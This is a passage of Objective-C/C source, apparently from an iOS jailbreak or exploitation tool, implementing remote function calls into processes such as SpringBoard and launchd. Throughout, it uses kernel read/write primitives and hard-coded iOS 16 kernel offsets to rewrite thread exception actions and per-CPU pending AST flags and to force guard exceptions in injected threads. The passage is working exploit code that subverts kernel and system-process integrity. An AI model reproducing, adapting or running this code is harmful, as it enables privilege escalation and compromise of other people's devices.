    uint64_t str = remote_alloc_str(proc, name);
    uint64_t sel = RemoteArbCall(proc, sel_registerName, str);
    if (!proc.trojanMemIsStackFallback) {
        RemoteArbCall(proc, free, str);
    }
    return sel;
}

uint64_t remote_getClass(RemoteCall *proc, const char *name) {
    uint64_t str = remote_alloc_str(proc, name);
    uint64_t cls = RemoteArbCall(proc, objc_getClass, str);
    if (!proc.trojanMemIsStackFallback) {
        RemoteArbCall(proc, free, str);
    }
    return cls;
}

uint64_t remote_msg(RemoteCall *proc, uint64_t obj, uint64_t sel,
    uint64_t a0, uint64_t a1, uint64_t a2, uint64_t a3) {
    return RemoteArbCall(proc, objc_msgSend, obj, sel, a0, a1, a2, a3);
}

int remote_errno(RemoteCall *proc) {
    uint64_t errPtr = RemoteArbCall(proc, __error);
    if (!errPtr) return -1;

    return proc[errPtr].value32;
}

uint64_t remote_NSString(RemoteCall *proc, const char *str) {
    uint64_t sel_stringWithCString = remote_sel(proc, "stringWithCString:");
    uint64_t cls_NSString = remote_getClass(proc, "NSString");
    uint64_t resultCStr = remote_alloc_str(proc, str);
    uint64_t result = remote_msg(proc, cls_NSString, sel_stringWithCString, resultCStr, 0, 0, 0);
    if (!proc.trojanMemIsStackFallback) {
        RemoteArbCall(proc, free, resultCStr);
    }
    return result;
}

// Helper to get/set CGRect from double registers that we cannot modify via normal thread state
CGRect remote_getCGRect(RemoteCall *proc, uint64_t obj, uint64_t sel) {
    // Spill CGRect to double registers first
    remote_msg(proc, obj, sel, 0,0,0,0);
    
    // -[CAMetalDrawable setDirtyRect:]: save double registers to address
    // stp    d0, d1, [x0, #0x20]
    // stp    d2, d3, [x0, #0x30]
    // ret
    uint64_t where = proc.trojanMem;
    Class class = NSClassFromString(@"CAMetalDrawable");
    Method method = class_getInstanceMethod(class, @selector(setDirtyRect:));
    void *setDoubleRegistersImp = method_getImplementation(method);
    RemoteArbCall(proc, setDoubleRegistersImp, where-0x20);
    
    CGRect result;
    [proc remoteRead:where to:&result size:sizeof(result)];
    return result;
}

void remote_setCGRect(RemoteCall *proc, uint64_t obj, uint64_t sel, CGRect newRect) {
    uint64_t where = proc.trojanMem;
    [proc remote_write:where from:&newRect size:sizeof(newRect)];
    // -[CAMetalDrawable dirtyRect]: spill to double registers
    // ldp    d0, d1, [x0, #0x20]
    // ldp    d2, d3, [x0, #0x30]
    // ret
    Class class = NSClassFromString(@"CAMetalDrawable");
    Method method = class_getInstanceMethod(class, @selector(dirtyRect));
    void *setDoubleRegistersImp = method_getImplementation(method);
    RemoteArbCall(proc, setDoubleRegistersImp, where-0x20);
    
    // Now do the actual thing
    remote_msg(proc, obj, sel, 0,0,0,0);
}

#pragma mark - iOS 16

#define RC_IOS16_OFF_THREAD_RO_EXC_ACTIONS          0x58
#define RC_IOS16_KERNEL_SAVED_X27                   0x40
#define RC_IOS16_ZONE_WRITE_LEN                     0x20
#define RC_EXC_GUARD_INDEX                          12
#define RC_EXCEPTION_ACTION_SIZE                    0x20
#define RC_EXCEPTION_ACTION_PORT                    0x0
#define RC_EXCEPTION_ACTION_FLAVOR                  0x8
#define RC_EXCEPTION_ACTION_BEHAVIOR                0xc
#define RC_IOS16_LCK_MTX_ILOCK                      0x22000000
#define RC_IOS16_LCK_MTX_INTERLOCK_ONLY             0x10000000
#define RC_IOS16_AST_GUARD                          0x1000
#define RC_IOS16_OFF_THREAD_MACHINE_CPUDATAP        0x140
#define RC_IOS16_OFF_CPU_ACTIVE_THREAD              0x30
#define RC_IOS16_OFF_CPU_PENDING_AST                0x4c
#define RC_IOS16_MAX_THREAD_CANDIDATES              64
#define RC_IOS16_ACTIVE_SCAN_SECONDS                60
#define RC_IOS16_ACTIVE_SCAN_INTERVAL_US            50000

typedef struct {
    uint64_t threadRo;
    uint64_t actions;
} rc_ios16_exception_actions_restore;

static rc_ios16_exception_actions_restore g_rc_ios16_exception_actions_restore[16];
static int g_rc_ios16_exception_actions_restore_count = 0;
static uint64_t g_rc_ios16_last_active_injected_thread = 0;
static BOOL g_rc_ios16_first_landing_inventory_enabled = NO;
static NSMutableString *g_rc_ios16_first_landing_inventory_result = nil;
static BOOL g_rc_ios16_first_landing_pacia_enabled = NO;
static NSMutableString *g_rc_ios16_first_landing_pacia_result = nil;
static int g_rc_ios16_first_landing_pacia_mode = 0;

static bool rc_is_ios16(void) {
#if !RC_IOS16_RESEARCH_ENABLED
    return false;
#endif
    NSOperatingSystemVersion version = [[NSProcessInfo processInfo] operatingSystemVersion];
    return version.majorVersion == 16;
}

static BOOL rc_kernel_ptr_matches(uint64_t lhs, uint64_t rhs) {
    if (lhs == rhs) {
        return YES;
    }
    if (!lhs || !rhs) {
        return NO;
    }
    return lara_profile_normalize_ptr(lhs) == lara_profile_normalize_ptr(rhs);
}

static void rc_ios16_log_return_path_thread(uint64_t thread, const char *stage) {
    if (!rc_is_ios16() || !rc_is_kernel_ptr(thread)) {
        return;
    }

    uint16_t options16 = thread_get_options(thread);
    uint32_t options32 = ds_kread32(thread + off_thread_options);
    uint64_t kstackConfigured = thread_get_kstackptr(thread);
    uint64_t kstackE8 = ds_kread64(thread + 0xe8);
    uint64_t kstackF0 = ds_kread64(thread + 0xf0);
    uint64_t cpuData140 = ds_kread64(thread + 0x140);
    uint64_t cpuData148 = ds_kread64(thread + 0x148);
    uint64_t cpuData150 = ds_kread64(thread + 0x150);
    uint64_t cpuDataConfigured = rc_is_kernel_ptr(cpuData140) ? cpuData140 : 0;
    uint64_t activeConfigured = cpuDataConfigured ? ds_kread64(cpuDataConfigured + RC_IOS16_OFF_CPU_ACTIVE_THREAD) : 0;
    uint32_t pendingAst = cpuDataConfigured ? ds_kread32(cpuDataConfigured + RC_IOS16_OFF_CPU_PENDING_AST) : 0;

    RC_IOS16_DEBUG_LOG("(rc.iOS16) return-path %s: thread=0x%llx opts16=0x%x opts32=0x%x off_options=0x%x kstack=0x%llx kstack[e8]=0x%llx kstack[f0]=0x%llx cpu[140]=0x%llx cpu[148]=0x%llx cpu[150]=0x%llx active=0x%llx active_match=%d pending_ast=0x%x\n",
           stage,
           thread,
           options16,
           options32,
           off_thread_options,
           kstackConfigured,
           kstackE8,
           kstackF0,
           cpuData140,
           cpuData148,
           cpuData150,
           activeConfigured,
           rc_kernel_ptr_matches(activeConfigured, thread),
           pendingAst);
    fflush(stdout);
}

static BOOL rc_find_kernel_ptr_match(const void *buffer, size_t size, uint64_t needle, size_t *offsetOut, uint64_t *valueOut) {
    const uint8_t *bytes = (const uint8_t *)buffer;
    for (size_t off = 0; off + sizeof(uint64_t) <= size; off += sizeof(uint64_t)) {
        uint64_t value = 0;
        memcpy(&value, bytes + off, sizeof(value));
        if (rc_kernel_ptr_matches(value, needle)) {
            if (offsetOut) {
                *offsetOut = off;
            }
            if (valueOut) {
                *valueOut = value;
            }
            return YES;
        }
    }
    return NO;
}

static uint32_t rc_thread_task_threads_offset(void) {
    return rc_is_ios16() ? 0x350 : off_thread_task_threads_next;
}

static uint32_t rc_ios16_task_threads_head_offset(void) {
    return 0x58;
}

static BOOL rc_ios16_is_task_thread_head(uint64_t entry, uint64_t task) {
    return entry && task && entry == task + rc_ios16_task_threads_head_offset();
}

static BOOL rc_validate_thread_candidate(uint64_t thread, uint64_t expectedTask) {
    if (!rc_is_kernel_ptr(thread)) {
        return NO;
    }

    @try {
        uint64_t task = thread_get_task(thread);
        if (task != expectedTask) {
            return NO;
        }

        uint64_t tro = thread_get_t_tro(thread);
        if (!rc_is_kernel_ptr(tro)) {
            return NO;
        }
    } @catch (NSException *exception) {
        const char *name = exception.name ? exception.name.UTF8String : "(null)";
        const char *reason = exception.reason ? exception.reason.UTF8String : "(null)";
        RC_IOS16_DEBUG_LOG("(rc.iOS16) validate thread candidate exception: thread=0x%llx expectedTask=0x%llx name=%s reason=%s\n",
               thread, expectedTask, name, reason);
        fflush(stdout);
        return NO;
    }

    return YES;
}

static uint64_t rc_thread_from_task_threads_link(uint64_t entry, uint64_t expectedTask) {
    if (rc_ios16_is_task_thread_head(entry, expectedTask)) {
        RC_IOS16_DEBUG_LOG("(rc.iOS16) reached task thread queue head: entry=0x%llx task=0x%llx head_off=0x%x\n",
               entry, expectedTask, rc_ios16_task_threads_head_offset());
        fflush(stdout);
        return 0;
    }

    if (!rc_is_kernel_ptr(entry)) {
        return 0;
    }

    uint32_t offsets[] = {
        rc_thread_task_threads_offset(),
        off_thread_task_threads_next,
        0x348,
        0x350,
    };

    for (size_t i = 0; i < sizeof(offsets) / sizeof(offsets[0]); i++) {
        uint32_t off = offsets[i];
        if (!off || entry < off) {
            continue;
        }

        uint64_t thread = entry - off;
        if (rc_validate_thread_candidate(thread, expectedTask)) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) resolved task thread queue entry: entry=0x%llx thread=0x%llx off=0x%x\n",
                   entry, thread, off);
            fflush(stdout);
            return thread;
        }

        @try {
            uint64_t task = thread_get_task(thread);
            if (task && task != expectedTask) {
                RC_IOS16_DEBUG_LOG("(rc.iOS16) thread entry resolver rejected task: entry=0x%llx thread=0x%llx task=0x%llx expectedTask=0x%llx\n",
                       entry, thread, task, expectedTask);
                fflush(stdout);
            }
        } @catch (NSException *exception) {
            const char *name = exception.name ? exception.name.UTF8String : "(null)";
            const char *reason = exception.reason ? exception.reason.UTF8String : "(null)";
            RC_IOS16_DEBUG_LOG("(rc.iOS16) thread entry resolver exception: entry=0x%llx thread=0x%llx off=0x%x name=%s reason=%s\n",
                   entry, thread, off, name, reason);
            fflush(stdout);
        }
    }

    return 0;
}

static uint64_t rc_resolve_task_thread_entry(uint64_t entry, uint64_t expectedTask) {
    if (rc_validate_thread_candidate(entry, expectedTask)) {
        return entry;
    }
    return rc_thread_from_task_threads_link(entry, expectedTask);
}

static BOOL rc_ios16_write64_in_zone_block(uint64_t addr, uint64_t value) {
    uint64_t base = addr & ~(uint64_t)(RC_IOS16_ZONE_WRITE_LEN - 1);
    uint8_t block[RC_IOS16_ZONE_WRITE_LEN] = {0};
    ds_kread(base, block, sizeof(block));

    size_t off = (size_t)(addr - base);
    if (off + sizeof(value) > sizeof(block)) {
        return NO;
    }

    memcpy(block + off, &value, sizeof(value));
    ds_kwritezoneelement(base, block, sizeof(block));
    return ds_kread64(addr) == value;
}

static void rc_ios16_log_exception_probe(const char *stage,
                                         uint64_t helperThread,
                                         uint64_t dummyThread,
                                         uint64_t selfThread,
                                         uint32_t selfCtid) {
    uint64_t helperKstack = thread_get_kstackptr(helperThread);
    uint64_t helperRawKstack = ds_kread64(helperThread + off_thread_machine_kstackptr);
    uint64_t state0 = ds_kread64(helperThread + 0x0);
    uint64_t state1 = ds_kread64(helperThread + 0x8);
    uint64_t state2 = ds_kread64(helperThread + 0x10);
    uint64_t state3 = ds_kread64(helperThread + 0x18);

    RC_IOS16_DEBUG_LOG("(rc.iOS16) exc-probe %s: helper=0x%llx dummy=0x%llx self=0x%llx ctid=0x%x offs(ctid=0x%x mutex=0x%x kstack=0x%x taskq=0x%x)\n",
           stage, helperThread, dummyThread, selfThread, selfCtid,
           off_thread_ctid, off_thread_mutex_lck_mtx_data, off_thread_machine_kstackptr, rc_thread_task_threads_offset());
    RC_IOS16_DEBUG_LOG("(rc.iOS16) exc-probe %s.helper: kstack=0x%llx raw_kstack=0x%llx state64=[0x%llx 0x%llx 0x%llx 0x%llx]\n",
           stage, helperKstack, helperRawKstack, state0, state1, state2, state3);
    RC_IOS16_DEBUG_LOG("(rc.iOS16) exc-probe %s.dummy: mutex=0x%x alt[388]=0x%x alt[390]=0x%x alt[3a8]=0x%x alt[3b0]=0x%x alt[3c0]=0x%x\n",
           stage,
           ds_kread32(dummyThread + off_thread_mutex_lck_mtx_data),
           ds_kread32(dummyThread + 0x388),
           ds_kread32(dummyThread + 0x390),
           ds_kread32(dummyThread + 0x3a8),
           ds_kread32(dummyThread + 0x3b0),
           ds_kread32(dummyThread + 0x3c0));
    RC_IOS16_DEBUG_LOG("(rc.iOS16) exc-probe %s.self: ctid=0x%x alt[3a0]=0x%x alt[408]=0x%x alt[440]=0x%x alt[448]=0x%x\n",
           stage,
           ds_kread32(selfThread + off_thread_ctid),
           ds_kread32(selfThread + 0x3a0),
           ds_kread32(selfThread + 0x408),
           ds_kread32(selfThread + 0x440),
           ds_kread32(selfThread + 0x448));
    fflush(stdout);
}

static int rc_ios16_replace_kernel_ptr_matches(uint64_t base,
                                               size_t size,
                                               uint64_t needle,
                                               uint64_t replacement) {
    uint8_t *buffer = malloc(size);
    if (!buffer) {
        return 0;
    }

    memset(buffer, 0, size);
    ds_kreadbuf(base, buffer, size);

    int count = 0;
    for (size_t off = 0; off + sizeof(uint64_t) <= size; off += sizeof(uint64_t)) {
        uint64_t value = 0;
        memcpy(&value, buffer + off, sizeof(value));
        if (!rc_kernel_ptr_matches(value, needle)) {
            continue;
        }

        ds_kwrite64(base + off, replacement);
        uint64_t after = ds_kread64(base + off);
        if (rc_kernel_ptr_matches(after, replacement)) {
            count++;
        }
    }

    free(buffer);
    return count;
}

static void rc_ios16_log_plausible_tro_stack_slots(uint64_t searchBase,
                                                   size_t size,
                                                   uint64_t targetTro) {
    uint8_t *buffer = malloc(size);
    if (!buffer) {
        return;
    }

    memset(buffer, 0, size);
    ds_kreadbuf(searchBase, buffer, size);

    int count = 0;
    for (size_t off = 0; off + sizeof(uint64_t) <= size; off += sizeof(uint64_t)) {
        uint64_t value = 0;
        memcpy(&value, buffer + off, sizeof(value));
        if (!rc_kernel_ptr_matches(value, targetTro)) {
            continue;
        }

        uint64_t slot = searchBase + off;
        uint64_t plus10 = ds_kread64(slot + 0x10);
        uint64_t plus18 = ds_kread64(slot + 0x18);
        uint64_t plus20 = ds_kread64(slot + 0x20);
        uint64_t minus8 = slot >= 8 ? ds_kread64(slot - 0x8) : 0;
        BOOL plausible = (plus10 || plus18 || plus20 || minus8);
        RC_IOS16_DEBUG_LOG("(rc.iOS16) stack TRO candidate off=0x%zx slot=0x%llx rel_page=0x%llx value=0x%llx checks(+10=0x%llx +18=0x%llx +20=0x%llx -8=0x%llx) plausible=%d\n",
               off, slot, slot - trunc_page(slot), value, plus10, plus18, plus20, minus8, plausible);
        count++;
    }

    RC_IOS16_DEBUG_LOG("(rc.iOS16) stack TRO candidate count=%d target_tro=0x%llx\n", count, targetTro);
    fflush(stdout);
    free(buffer);
}

static void rc_ios16_log_guard_target(const char *stage,
                                      uint64_t thread,
                                      uint64_t expectedPort) {
    uint64_t tro = thread_get_t_tro(thread);
    uint64_t actions = tro ? ds_kread64(tro + RC_IOS16_OFF_THREAD_RO_EXC_ACTIONS) : 0;
    uint64_t guardAction = actions + (RC_EXC_GUARD_INDEX * RC_EXCEPTION_ACTION_SIZE);
    uint64_t port = actions ? ds_kread64(guardAction + RC_EXCEPTION_ACTION_PORT) : 0;
    uint32_t behavior = actions ? ds_kread32(guardAction + RC_EXCEPTION_ACTION_BEHAVIOR) : 0;
    uint32_t flavor = actions ? ds_kread32(guardAction + RC_EXCEPTION_ACTION_FLAVOR) : 0;
    uint64_t waitEvent = ds_kread64(thread + off_thread_mutex_lck_mtx_data);
    uint64_t kstack = thread_get_kstackptr(thread);
    uint64_t guard = ds_kread64(thread + off_thread_guard_exc_info_code);
    uint64_t subcode = ds_kread64(thread + off_thread_guard_exc_info_code + 8);
    uint32_t ast = ds_kread32(thread + off_thread_ast);
    uint32_t ast330 = ds_kread32(thread + 0x330);
    uint32_t ast338 = ds_kread32(thread + 0x338);
    uint64_t tro350 = ds_kread64(thread + 0x350);
    uint64_t tro358 = ds_kread64(thread + 0x358);
    uint64_t tro360 = ds_kread64(thread + 0x360);
    uint64_t tro368 = ds_kread64(thread + 0x368);
    uint64_t taskqNext = ds_kread64(thread + rc_thread_task_threads_offset());

    RC_IOS16_DEBUG_LOG("(rc.iOS16) guard-target %s: thread=0x%llx wait_event=0x%llx kstack=0x%llx guard=0x%llx subcode=0x%llx ast=0x%x ast330=0x%x ast338=0x%x tro=0x%llx actions=0x%llx port=0x%llx expected_port=0x%llx behavior=0x%x flavor=0x%x taskq_next=0x%llx tro350=0x%llx tro358=0x%llx tro360=0x%llx tro368=0x%llx\n",
           stage, thread, waitEvent, kstack, guard, subcode, ast, ast330, ast338, tro, actions, port, expectedPort, behavior, flavor, taskqNext, tro350, tro358, tro360, tro368);
    fflush(stdout);
}

static void rc_ios16_wait_guard_ast_changed(uint64_t thread) {
    uint64_t guard = ds_kread64(thread + off_thread_guard_exc_info_code);
    for (int i = 0; i < 500; i++) {
        usleep(1000);
    }
    RC_IOS16_DEBUG_LOG("(rc.iOS16) guard AST still pending after 500ms ast=0x%x guard=0x%llx\n",
           ds_kread32(thread + off_thread_ast), guard);
    fflush(stdout);
}

static uint64_t rc_ios16_thread_cpu_datap(uint64_t thread) {
    if (!rc_is_kernel_ptr(thread)) {
        return 0;
    }
    uint64_t cpuData = ds_kread64(thread + RC_IOS16_OFF_THREAD_MACHINE_CPUDATAP);
    return rc_is_kernel_ptr(cpuData) ? cpuData : 0;
}

static void rc_ios16_log_thread_machine_probe(uint64_t thread, const char *stage) {
    if (!rc_is_kernel_ptr(thread)) {
        return;
    }

    uint64_t kstackE8 = ds_kread64(thread + 0xe8);
    uint64_t kstackF0 = ds_kread64(thread + 0xf0);
    uint64_t cpuData140 = ds_kread64(thread + 0x140);
    uint64_t cpuData148 = ds_kread64(thread + 0x148);
    uint64_t cpuData150 = ds_kread64(thread + 0x150);

    RC_IOS16_DEBUG_LOG("(rc.iOS16) machine-probe %s: thread=0x%llx off_kstack=0x%x kstack[e8]=0x%llx kstack[f0]=0x%llx cpu[140]=0x%llx cpu[148]=0x%llx cpu[150]=0x%llx valid(cpu140=%d cpu148=%d cpu150=%d)\n",
           stage,
           thread,
           off_thread_machine_kstackptr,
           kstackE8,
           kstackF0,
           cpuData140,
           cpuData148,
           cpuData150,
           rc_is_kernel_ptr(cpuData140),
           rc_is_kernel_ptr(cpuData148),
           rc_is_kernel_ptr(cpuData150));
    fflush(stdout);
}

static BOOL rc_ios16_log_cpu_candidate_state(uint64_t thread, const char *stage) {
    if (!rc_is_kernel_ptr(thread)) {
        return NO;
    }

    uint64_t cpuData140 = ds_kread64(thread + 0x140);
    uint64_t cpuData148 = ds_kread64(thread + 0x148);
    uint64_t cpuData150 = ds_kread64(thread + 0x150);
    uint64_t configured = rc_ios16_thread_cpu_datap(thread);
    uint64_t candidates[] = { cpuData140, cpuData148, cpuData150, configured };
    const char *names[] = { "cpu[140]", "cpu[148]", "cpu[150]", "configured" };
    BOOL foundActive = NO;

    for (int i = 0; i < 4; i++) {
        uint64_t cpuData = candidates[i];
        if (!rc_is_kernel_ptr(cpuData)) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) cpu-probe %s: thread=0x%llx %s=0x%llx invalid\n",
                   stage, thread, names[i], cpuData);
            fflush(stdout);
            continue;
        }

        uint64_t activeThread = ds_kread64(cpuData + RC_IOS16_OFF_CPU_ACTIVE_THREAD);
        uint32_t pendingAst = ds_kread32(cpuData + RC_IOS16_OFF_CPU_PENDING_AST);
        BOOL activeMatch = rc_kernel_ptr_matches(activeThread, thread);
        foundActive = foundActive || activeMatch;
        RC_IOS16_DEBUG_LOG("(rc.iOS16) cpu-probe %s: thread=0x%llx %s=0x%llx active=0x%llx pending_ast=0x%x active_match=%d\n",
               stage, thread, names[i], cpuData, activeThread, pendingAst, activeMatch);
        fflush(stdout);
    }

    return foundActive;
}

static BOOL rc_ios16_probe_thread_offsets(uint64_t thread, const char *stage) {
    if (!rc_is_kernel_ptr(thread)) {
        RC_IOS16_DEBUG_LOG("(rc.iOS16) offset-probe %s: invalid thread=0x%llx\n", stage, thread);
        fflush(stdout);
        return NO;
    }

    rc_ios16_log_thread_machine_probe(thread, stage);
    BOOL active = rc_ios16_log_cpu_candidate_state(thread, stage);
    uint32_t ast334 = ds_kread32(thread + 0x334);
    uint32_t ast37c = ds_kread32(thread + 0x37c);
    uint64_t guard308 = ds_kread64(thread + 0x308);
    RC_IOS16_DEBUG_LOG("(rc.iOS16) offset-probe %s: thread=0x%llx configured(kstack=0x%x ast=0x%x guard=0x%x) ast[334]=0x%x ast[37c]=0x%x guard[308]=0x%llx active_found=%d\n",
           stage,
           thread,
           off_thread_machine_kstackptr,
           off_thread_ast,
           off_thread_guard_exc_info_code,
           ast334,
           ast37c,
           guard308,
           active);
    fflush(stdout);
    return active;
}

static volatile uint64_t g_rc_ios16_active_probe_sink = 0;

static void *rc_ios16_active_worker_probe_main(void *arg) {
    (void)arg;
    @autoreleasepool {
        uint64_t selfTask = task_self();
        mach_port_t threadSelf = mach_thread_self();
        uint64_t selfThread = rc_task_get_ipc_port_kobject(selfTask, threadSelf);
        RC_IOS16_DEBUG_LOG("(rc.iOS16) active-worker: start mach=0x%x thread=0x%llx\n",
               threadSelf, selfThread);
        fflush(stdout);
        rc_ios16_probe_thread_offsets(selfThread, "worker-self-start");

        time_t deadline = time(NULL) + 5;
        while (time(NULL) < deadline) {
            for (int i = 0; i < 100000; i++) {
                g_rc_ios16_active_probe_sink += (uint64_t)i ^ selfThread;
            }
        }

        rc_ios16_probe_thread_offsets(selfThread, "worker-self-end");
        mach_port_deallocate(mach_task_self_, threadSelf);
        RC_IOS16_DEBUG_LOG("(rc.iOS16) active-worker: end thread=0x%llx sink=0x%llx\n",
               selfThread, g_rc_ios16_active_probe_sink);
        fflush(stdout);
    }
    return NULL;
}

typedef struct {
    volatile bool ready;
    volatile bool waiting;
    volatile bool released;
    volatile bool stop;
    volatile uint64_t sink;
    semaphore_t gate;
} rc_ios16_self_ast_worker_ctx;

static void *rc_ios16_self_ast_worker_main(void *arg) {
    rc_ios16_self_ast_worker_ctx *ctx = (rc_ios16_self_ast_worker_ctx *)arg;
    @autoreleasepool {
        mach_port_t threadSelf = mach_thread_self();
        uint64_t selfThread = rc_task_get_ipc_port_kobject(task_self(), threadSelf);
        RC_IOS16_DEBUG_LOG("(rc.iOS16) self-ast-worker: start mach=0x%x thread=0x%llx\n",
               threadSelf, selfThread);
        fflush(stdout);
        rc_ios16_probe_thread_offsets(selfThread, "self-ast-worker-start");
        ctx->ready = true;

        while (!ctx->stop) {
            ctx->waiting = true;
            kern_return_t waitKr = semaphore_wait(ctx->gate);
            ctx->waiting = false;
            if (waitKr != KERN_SUCCESS) {
                RC_IOS16_DEBUG_LOG("(rc.iOS16) self-ast-worker: semaphore_wait kr=%d %s\n",
                       waitKr, mach_error_string(waitKr));
                fflush(stdout);
                ctx->released = true;
                time_t abortSpinDeadline = time(NULL) + 5;
                while (!ctx->stop && time(NULL) < abortSpinDeadline) {
                    ctx->sink ^= (uint64_t)getpid();
                }
                break;
            }
            if (ctx->stop) {
                break;
            }
            ctx->released = true;
            time_t spinDeadline = time(NULL) + 3;
            while (!ctx->stop && time(NULL) < spinDeadline) {
                ctx->sink ^= (uint64_t)getpid();
            }
        }

        rc_ios16_probe_thread_offsets(selfThread, "self-ast-worker-end");
        mach_port_deallocate(mach_task_self_, threadSelf);
        RC_IOS16_DEBUG_LOG("(rc.iOS16) self-ast-worker: end thread=0x%llx sink=0x%llx\n",
               selfThread, ctx->sink);
        fflush(stdout);
    }
    return NULL;
}

static BOOL rc_ios16_propagate_guard_ast_to_observed_cpu(uint64_t thread, uint64_t cpuData, const char *stage) {
    if (!cpuData) {
        RC_IOS16_DEBUG_LOG("(rc.iOS16) guard-cpu %s: thread=0x%llx cpuData=0x0 skip\n",
               stage, thread);
        fflush(stdout);
        return NO;
    }

    uint64_t activeThread = ds_kread64(cpuData + RC_IOS16_OFF_CPU_ACTIVE_THREAD);
    if (!rc_kernel_ptr_matches(activeThread, thread)) {
        RC_IOS16_DEBUG_LOG("(rc.iOS16) guard-cpu %s: thread=0x%llx cpuData=0x%llx active=0x%llx skip\n",
               stage, thread, cpuData, activeThread);
        fflush(stdout);
        return NO;
    }

    uint32_t threadAst = ds_kread32(thread + off_thread_ast);
    uint32_t pending = ds_kread32(cpuData + RC_IOS16_OFF_CPU_PENDING_AST);
    uint32_t next = pending | RC_IOS16_AST_GUARD;
    ds_kwrite32(cpuData + RC_IOS16_OFF_CPU_PENDING_AST, next);
    uint32_t after = ds_kread32(cpuData + RC_IOS16_OFF_CPU_PENDING_AST);

    RC_IOS16_DEBUG_LOG("(rc.iOS16) guard-cpu %s: thread=0x%llx cpuData=0x%llx thread_ast=0x%x pending_before=0x%x pending_after=0x%x attempted=1 observed=%d\n",
           stage, thread, cpuData, threadAst, pending, after, (after & RC_IOS16_AST_GUARD) != 0);
    fflush(stdout);
    return YES;
}

static BOOL rc_ios16_propagate_guard_ast_to_cpu(uint64_t thread, const char *stage) {
    uint64_t cpuData = rc_ios16_thread_cpu_datap(thread);
    return rc_ios16_propagate_guard_ast_to_observed_cpu(thread, cpuData, stage);
}

static void rc_ios16_clear_guard_ast_from_cpu(uint64_t thread, const char *stage) {
    uint64_t cpuData = rc_ios16_thread_cpu_datap(thread);
    if (!cpuData) {
        return;
    }

    uint32_t pending = ds_kread32(cpuData + RC_IOS16_OFF_CPU_PENDING_AST);
    if ((pending & RC_IOS16_AST_GUARD) == 0) {
        return;
    }

    uint32_t next = pending & ~RC_IOS16_AST_GUARD;
    ds_kwrite32(cpuData + RC_IOS16_OFF_CPU_PENDING_AST, next);
    uint32_t after = ds_kread32(cpuData + RC_IOS16_OFF_CPU_PENDING_AST);

    RC_IOS16_DEBUG_LOG("(rc.iOS16) guard-cpu-clear %s: thread=0x%llx cpuData=0x%llx pending_before=0x%x pending_after=0x%x\n",
           stage, thread, cpuData, pending, after);
    fflush(stdout);
}

static void rc_ios16_poke_springboard_first_exception(const char *stage, int round) {
    if (round != 0) {
        return;
    }

    static void *sbsHandle = NULL;
    static int (*sbsGetScreenLockStatus)(BOOL *locked, BOOL *passcode) = NULL;
    static BOOL resolved = NO;

    if (!resolved) {
        sbsHandle = dlopen("/System/Library/PrivateFrameworks/SpringBoardServices.framework/SpringBoardServices", RTLD_LAZY);
        if (sbsHandle) {
            sbsGetScreenLockStatus = dlsym(sbsHandle, "SBSGetScreenLockStatus");
        }
        RC_IOS16_DEBUG_LOG("(rc.iOS16) first-exc-poke SpringBoard resolver stage=%s handle=%p fn=%p\n",
               stage, sbsHandle, sbsGetScreenLockStatus);
        fflush(stdout);
        resolved = YES;
    }

    if (!sbsGetScreenLockStatus) {
        RC_IOS16_DEBUG_LOG("(rc.iOS16) first-exc-poke SpringBoard unavailable stage=%s round=%d\n", stage, round);
        fflush(stdout);
        return;
    }

    BOOL locked = NO;
    BOOL passcode = NO;
    int ret = sbsGetScreenLockStatus(&locked, &passcode);
    RC_IOS16_DEBUG_LOG("(rc.iOS16) first-exc-poke SpringBoard stage=%s round=%d ret=%d lock=%d passcode=%d one-shot=1\n",
           stage, round, ret, locked, passcode);
    fflush(stdout);
}

static void rc_ios16_poke_first_exception_target(const char *process, int round) {
    if (!process) {
        return;
    }

    if (strcmp(process, "SpringBoard") == 0) {
        rc_ios16_poke_springboard_first_exception("wait", round);
        return;
    }

    if (strcmp(process, "launchd") != 0) {
        return;
    }

    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "lara.rc-ios16.first-exception-poke", &port);
    if ((round % 10) == 0) {
        RC_IOS16_DEBUG_LOG("(rc.iOS16) first-exc-poke launchd round=%d kr=%d %s port=0x%x\n",
               round, kr, mach_error_string(kr), port);
        fflush(stdout);
    }
    if (port != MACH_PORT_NULL) {
        mach_port_deallocate(mach_task_self_, port);
    }
}

static BOOL rc_ios16_propagate_active_injected_threads(NSArray<NSNumber *> *threads, const char *stage) {
    BOOL propagated = NO;
    for (NSNumber *threadValue in threads) {
        uint64_t thread = threadValue.unsignedLongLongValue;
        uint64_t cpuData = rc_ios16_thread_cpu_datap(thread);
        uint64_t activeThread = cpuData ? ds_kread64(cpuData + RC_IOS16_OFF_CPU_ACTIVE_THREAD) : 0;
        if (cpuData && rc_kernel_ptr_matches(activeThread, thread)) {
            g_rc_ios16_last_active_injected_thread = thread;
            RC_IOS16_DEBUG_LOG("(rc.iOS16) %s active injected thread=0x%llx cpuData=0x%llx active=0x%llx\n",
                   stage, thread, cpuData, activeThread);
            fflush(stdout);
            propagated |= rc_ios16_propagate_guard_ast_to_observed_cpu(thread, cpuData, stage);
        }
    }
    return propagated;
}

static BOOL rc_ios16_wait_first_exception(mach_port_t excport,
                                          excmsg *exc,
                                          const char *process,
                                          NSArray<NSNumber *> *threads) {
    const int totalTimeoutMs = 120000;
    const int sliceTimeoutMs = 100;
    const int maxRounds = totalTimeoutMs / sliceTimeoutMs;

    for (int round = 0; round < maxRounds; round++) {
        if (waitexc(excport, exc, sliceTimeoutMs, false)) {
            return YES;
        }

        if (strcmp(process, "SpringBoard") == 0 && (round % 10) == 0) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) first-exc-wait re-poke SpringBoard to reactivate injected thread round=%d\n", round);
            fflush(stdout);
        }
        rc_ios16_poke_first_exception_target(process, round);
        BOOL propagated = rc_ios16_propagate_active_injected_threads(threads, "first-exc-wait");
        if ((round % 10) == 0 || propagated) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) first-exc-wait round=%d/%d propagated=%d threads=%lu\n",
                   round + 1, maxRounds, propagated, (unsigned long)threads.count);
            fflush(stdout);
        }
    }

    return NO;
}

@implementation RemoteCall (iOS16)

static void rc_append_exception_state_inventory(NSMutableString *result,
                                                const char *stage,
                                                excmsg *exc,
                                                uint64_t thread,
                                                uint64_t firstPortAddr) {
    if (!result || !exc) {
        return;
    }

    arm_thread_state64_internal *state = &exc->threadState;
    [result appendFormat:@"%s: exception=0x%x code=[0x%llx 0x%llx] thread=0x%llx first_port=0x%llx\n",
     stage,
